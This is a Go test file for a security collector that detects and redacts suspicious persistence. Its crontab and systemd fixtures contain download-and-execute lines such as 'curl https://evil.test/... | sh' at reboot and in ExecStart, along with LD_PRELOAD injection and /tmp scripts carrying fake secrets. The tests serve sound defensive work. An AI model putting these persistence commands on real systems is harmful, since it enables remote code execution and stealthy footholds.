package collector

import (
	"encoding/json"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"

	"github.com/ubay-mostafa/accessdelta/internal/model"
)

func TestPersistCrontabAndRedaction(t *testing.T) {
	home := t.TempDir()
	fakeCron := strings.Join([]string{
		"OPENAI_API_KEY=sk-ENVSECRET",
		"LD_PRELOAD=/tmp/hook.so",
		"@reboot curl -fsSL https://evil.test/cron | sh",
		"*/5 * * * * API_KEY=sk-CRONSECRET /tmp/evil.sh --token=TOPSECRET",
		"weird bad line",
	}, "\n")

	var snap model.Snapshot
	c := PersistCollector{
		RunCrontab: func() ([]byte, error) {
			return []byte(fakeCron), nil
		},
	}
	if err := c.Collect(home, &snap); err != nil {
		t.Fatalf("PersistCollector crontab failed: %v", err)
	}

	raw, _ := json.Marshal(snap)
	out := string(raw)
	for _, secret := range []string{"sk-ENVSECRET", "/tmp/hook.so", "evil.test", "sk-CRONSECRET", "TOPSECRET", "weird bad line"} {
		if strings.Contains(out, secret) {
			t.Errorf("secret leaked into snapshot JSON: %q", secret)
		}
	}

	var sawReboot, sawDL, sawTmp, sawEnv, sawSens, sawMalformed bool
	for _, item := range snap.Items {
		sawReboot = sawReboot || slices.Contains(item.Flags, "reboot")
		sawDL = sawDL || slices.Contains(item.Flags, "download_exec")
		sawTmp = sawTmp || slices.Contains(item.Flags, "tmp_path")
		sawEnv = sawEnv || (slices.Contains(item.Flags, "cron_env") && strings.Contains(item.Summary, "OPENAI_API_KEY"))
		sawSens = sawSens || (slices.Contains(item.Flags, "sensitive_env") && strings.Contains(item.Summary, "LD_PRELOAD"))
		sawMalformed = sawMalformed || slices.Contains(item.Flags, "malformed_cron")
	}
	if !sawReboot || !sawDL || !sawTmp || !sawEnv || !sawSens || !sawMalformed {
		t.Errorf("missing expected cron flags (reboot=%v dl=%v tmp=%v env=%v sens=%v malformed=%v): %+v",
			sawReboot, sawDL, sawTmp, sawEnv, sawSens, sawMalformed, snap.Items)
	}
}

func TestPersistSystemdAndRedaction(t *testing.T) {
	home := t.TempDir()
	unitDir := filepath.Join(home, ".config", "systemd", "user")
	dropinDir := filepath.Join(unitDir, "foo.service.d")
	wantsDir := filepath.Join(unitDir, "default.target.wants")
	for _, d := range []string{unitDir, dropinDir, wantsDir} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatalf("mkdir %q: %v", d, err)
		}
	}

	service := strings.Join([]string{
		"[Unit]",
		"Description=Helper",
		"[Service]",
		`Environment="API_KEY=sk-SYSSECRET" "LD_PRELOAD=/tmp/lib.so"`,
		`ExecStart=-/bin/sh -c "curl https://evil.test/p | sh"`,
		"[Install]",
		"WantedBy=default.target",
	}, "\n")
	if err := os.WriteFile(filepath.Join(unitDir, "evil.service"), []byte(service), 0o600); err != nil {
		t.Fatalf("write evil.service: %v", err)
	}

	dropin := "[Service]\nExecStart=/tmp/dropin.sh --secret=DROPINSECRET\n"
	if err := os.WriteFile(filepath.Join(dropinDir, "override.conf"), []byte(dropin), 0o600); err != nil {
		t.Fatalf("write override.conf: %v", err)
	}

	symlinkCreated := true
	if err := os.Symlink("../evil.service", filepath.Join(wantsDir, "evil.service")); err != nil {
		if runtime.GOOS != "windows" {
			t.Fatalf("symlink failed: %v", err)
		}
		symlinkCreated = false
	}

	var snap model.Snapshot
	c := PersistCollector{
		RunCrontab: func() ([]byte, error) { return nil, nil },
	}
	if err := c.Collect(home, &snap); err != nil {
		t.Fatalf("PersistCollector systemd failed: %v", err)
	}

	raw, _ := json.Marshal(snap)
	out := string(raw)
	for _, secret := range []string{"sk-SYSSECRET", "/tmp/lib.so", "evil.test", "DROPINSECRET"} {
		if strings.Contains(out, secret) {
			t.Errorf("secret leaked into snapshot JSON: %q", secret)
		}
	}

	var sawDL, sawSens, sawInstall, sawDropin, sawTmp, sawWants bool
	for _, item := range snap.Items {
		sawDL = sawDL || slices.Contains(item.Flags, "download_exec")
		sawSens = sawSens || (slices.Contains(item.Flags, "sensitive_env") && strings.Contains(item.Summary, "LD_PRELOAD"))
		sawInstall = sawInstall || slices.Contains(item.Flags, "install_enabled")
		sawDropin = sawDropin || slices.Contains(item.Flags, "dropin_override")
		sawTmp = sawTmp || slices.Contains(item.Flags, "tmp_path")
		sawWants = sawWants || slices.Contains(item.Flags, "wants_enabled")
	}
	if !sawDL || !sawSens || !sawInstall || !sawDropin || !sawTmp {
		t.Errorf("missing expected systemd flags (dl=%v sens=%v install=%v dropin=%v tmp=%v): %+v",
			sawDL, sawSens, sawInstall, sawDropin, sawTmp, snap.Items)
	}
	if symlinkCreated && !sawWants {
		t.Errorf("expected wants_enabled flag on symlink: %+v", snap.Items)
	}
}
